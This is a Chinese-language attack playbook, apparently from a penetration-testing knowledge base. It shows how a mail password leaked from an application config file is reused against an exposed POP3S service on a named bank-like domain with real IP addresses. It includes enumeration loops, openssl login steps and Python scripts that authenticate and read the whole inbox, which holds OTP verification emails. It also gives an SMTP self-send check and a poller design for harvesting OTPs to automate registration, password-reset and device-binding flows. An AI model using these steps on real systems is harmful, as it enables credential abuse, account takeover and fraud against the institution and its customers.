# 邮件主机 POP3S(995) 公网多实例开放 + 泄露邮箱口令复用 → 认证读取全 INBOX（受控收码箱，含银行 OTP 邮件）

> 适用面：目标是「自建邮件域 + MTA + 应用配置里明文存业务发信账号」这一类。核心是两个常见缺陷叠加：
> ① POP3S(995) 没做源 IP 限制就暴露到公网；② 该邮箱口令在应用配置里明文可读。
> 叠加后 = 一个能从公网随时轮询、完全受控的收件箱，可直接吃掉注册/开户流程的邮箱验证码。
> 不是 CVE，是配置问题，与产品版本无关。**同一个邮件域往往有多台 MTA，必须逐台逐端口测。**

## 0. 与同环境其他条目的边界
- **KB `mx-host-smtp465-submission-leaked-app-mail-cred-auth-relay`（465/Postfix）**：同一组口令，证明的是 **出站（发信）** ——以官方域 AUTH 成功并完成外部投递。
- **本条**：证明 **入站（读/收）** ——995 POP3S 认证成功后可 STAT/LIST/RETR 全箱。
- 两条是同一凭据的收/发两侧，互补，不能互相替代；拿到结果应一起看。
- 若目标只开 25（入站 MX），本条与上条都不成立。

## 1. 前置
1. 已从泄露点取到 `<USER>@<DOMAIN>` 的口令（本例来自应用主机 `C:\inetpub\...\appsettings.json` 的 `MailConfiguration` 段明文 `user`/`password`，与 465 条目同源）。读配置时把 host/port/from 一并抄下，可预判 MTA 产品与端口策略。
2. `<MAIL_IP>:995/tcp` 公网可达。实测常见形态：110/143/993 **均被过滤**，只剩隐式 TLS 的 995 —— 先扫再试，别默认 110。
3. 本机 openssl + python3；做闭环取证还需 `<MAIL_IP>:465` 可达且同凭据能发信。
4. POP3 是裸 TCP，不经 HTTP 代理（Go 直连 / Python 不设 proxy，curl 场景加 `--noproxy '*'` 也不够，POP3 不要走 HTTP 代理）。

## 2. 先枚举这个域下所有 MTA 主机（关键经验）
一个银行/企业邮件域常见 `mail.` / `mail2.` / `smtp.` / 裸 A 记录多台主机，**同一把口令在不同主机上有的通、有的不通**。
```bash
for h in mail mail2 smtp pop3 imap mx mx1 webmail; do echo -n "$h: "; dig +short $h.<DOMAIN> | tr '\n' ' '; echo; done
dig +short <DOMAIN> MX
# 已知主机逐台测 995
for ip in <IP1> <IP2> <IP3>; do
  timeout 5 bash -c "echo >/dev/tcp/$ip/995" && echo "$ip 995_OPEN" || echo "$ip 995_CLOSED"
done
```
本例：`mail.<DOMAIN>` → 200.71.228.214，`mail2.<DOMAIN>` → 200.71.228.211，**两台 995 都通、同一把泄露口令都有效**；但 .214 的 465 submission 曾测为阴性，不能拿它否定 .211 的 995。**端口/主机不可互相推断。**

## 3. 抓 banner + 认证（隐式 TLS）
```bash
openssl s_client -connect <MAIL_IP>:995 -quiet -crlf
```
交互输入：
```
USER <USER>@<DOMAIN>
PASS <MAILPASS>
STAT
QUIT
```
命中形态（实测原文）：
```
+OK POP3 ready
+OK                                       <- USER 应答
+OK server ready                          <- PASS 应答（各实现措辞不同，只要 +OK）
+OK 8 62629                               <- STAT：封数 + 总字节
+OK mail.<DOMAIN> Zimbra POP3 server closing connection   <- QUIT，顺手取产品指纹
```
证书可确认打的是不是目标自家 MTA：`CN=*. <DOMAIN>`，`O=<机构名> SA`，Sectigo OV。
`AUTH PLAIN <base64(\0user\0pass)>` 等价可用。

## 4. 脚本版（留证据 / 后续轮询都靠它）
```python
import socket, ssl
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection(('<MAIL_IP>', 995), timeout=15),
                    server_hostname='<MAIL_HOST>')
f = s.makefile('rwb')
rd = lambda: f.readline().decode(errors='replace').strip()
print('BANNER:', rd())
for cmd in (b'USER <USER>@<DOMAIN>', b'PASS <MAILPASS>', b'STAT', b'LIST', b'QUIT'):
    f.write(cmd + b'\r\n'); f.flush(); print(cmd.decode(), '->', rd())
```

## 5. 读箱：证「能读全部」而不是「有一封信」
```
LIST            -> +OK N messages，逐条序号 + 字节
RETR <n>        -> +OK <bytes> octets，随后完整 MIME 头 + 正文，末行 "."（正文单行 "." 会 dot-stuffing 成 ".."）
TOP <n> 0       -> 只取头（省流量的预筛）
```
必须至少 `RETR` 成功一封并看到真实 Subject/From/Received —— 只有 STAT 不算能读。
本例 8 封全部 RETR 成功，其中 3 封是业务系统发的验证码邮件（`Subject: ZZOTP....`，正文形如 `ZZOTP verificacion 9217`），**即该箱可直接作为 OTP 收码箱**。

## 6. 闭环：证明它是活的受控收件箱（端口 465 通时才做）
从同一账号向自己发一封带随机标记的信，再回读：
```python
import smtplib, ssl
s = smtplib.SMTP_SSL('<MAIL_HOST>', 465, context=ssl.create_default_context(), timeout=20)
s.login('<USER>@<DOMAIN>', '<MAILPASS>')
s.sendmail('<USER>@<DOMAIN>', ['<USER>@<DOMAIN>'],
           'Subject: zz pop3 recv probe <marker>\r\nFrom: <USER>@<DOMAIN>\r\n'
           'To: <USER>@<DOMAIN>\r\n\r\nclosed-loop receive test')
s.quit()
```
等 10~30s 后重连 → `STAT` 封数 +1 → `RETR <新序号>` 取回该主题。
若 465 被封（本例 .214 曾阴性），**不等于收信链不成立**：箱内已有业务方真实投递的邮件（OTP 邮件即为证据）就足以证明它能被外部投递，只是不能用官方域自发。

## 7. 判据汇总
成立需同时满足：995 开放 + banner/证书为目标邮件主机 + USER/PASS 双 `+OK` + STAT 返回封/字节 + RETR 出正文（+ 闭环自发自收 或 箱内已有真实业务投递）。
其意义不在「能读信」，而在 **邮箱归属可控**：之后任何把验证码投进该箱的流程（注册、开户、改密、设备绑定）都能自动闭环。

## 8. 阴性对照 / 失败时的常见原因
- **必做的对照**：不存在的账号 → `USER zznoexist...@<DOMAIN>` 也回 `+OK`，`PASS ...` 才回 `-ERR LOGIN failed`。说明 **USER 应答不是账号存在性 oracle，只有 PASS 的 `+OK` 才算凭据有效**；别把 `+OK` 当成功。
- `-ERR [AUTH] Authentication failed` / `invalid user or password`：口令错；或账号被限制只许 IMAP/只许内网；先改 IMAP 993 复测，并确认口令不是从只用于别处的配置抄来的。
- 连接超时 / 立刻 RST：该主机 995 未对外放行（同一域另一台可能开着，见第 2 节）。
- 连上即断：前置有源 IP 白名单或限连，改单连接顺序执行、降低频率。
- TLS `certificate verify failed`：用 `CERT_NONE` 或 `s_client` 不加 `-verify_return_error`，`servername` 填对域名。
- 认证通过但 LIST 只有系统信：账号是纯发信（no-reply 类）账号，价值仍是收自己的 OTP，不必等客户往来信。
- 不要把这把口令当通用口令：本例同一凭据在 443 的 net2ftp 表单登录返回 `ftp_login(): Login incorrect` —— 是邮箱口令，不是 FTP 口令。

## 9. 后续动作
- 轮询器：每 20~30s 重连一次只发 `STAT`，封数变化再 `RETR` 新序号 + `QUIT`（短连接，别长连占着）。多主机时任意一台都读同一箱，择低负载的一台。
- 共享业务账号，注意别大并发；OTP 到手后可选 `DELE`（会打乱序号，先在本地维护映射）。
- 配合 465 发信件目一起用：发信造场景 + 本箱收验证码，即可把「邮箱归属」这一环全部自动化。

## 10. 证据要点（脱敏）
- `200.71.228.211:995`（mail2）：banner `+OK POP3 ready`；`USER <USER>@<DOMAIN>` → `+OK`；`PASS <REDACTED>` → `+OK server ready`；`STAT` → `+OK 8 62629`；`LIST` → 1..8（13135…1943）；`RETR 6` → `From: <业务发信账号>@<DOMAIN>`、`Subject: ZZOTP33961-...`、正文 `ZZOTP verificacion ...`；`QUIT` → `Zimbra POP3 server closing connection`
- 同组 `200.71.228.214:995`（mail）：同凭据 `+OK server ready`、`STAT +OK 5 56851`，并曾做 465 自发闭环（4→5）
- 对照（否定）：`USER zznoexist912@<DOMAIN>` → `+OK`，`PASS WrongPass$77` → `-ERR LOGIN failed`